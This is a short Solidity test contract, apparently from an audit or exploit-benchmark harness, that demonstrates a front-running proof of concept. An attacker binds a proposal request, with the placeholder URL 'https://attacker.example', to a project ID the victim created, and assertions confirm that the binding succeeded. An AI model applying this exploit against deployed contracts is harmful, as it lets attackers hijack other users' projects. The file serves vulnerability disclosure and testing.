// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA77);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Victim creates a project, so projects[pid].id != 0.
        vm.prank(victim);
        bytes32 pid = blueprint.createProjectID();

        // Attacker attempts to bind a proposal request to the victim's projectId
        // (front-running the victim's follow-up proposal request).
        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequest.selector,
                pid,
                "YXR0YWNrZXI=",
                "https://attacker.example"
            )
        );

        assertTrue(ok, "attacker could not bind proposal to victim project");
        bytes32 reqId = abi.decode(ret, (bytes32));
        assertTrue(reqId != bytes32(0), "empty requestID");
        assertEq(
            blueprint.getLatestProposalRequestID(attacker),
            reqId,
            "proposal not bound to attacker"
        );
    }
}
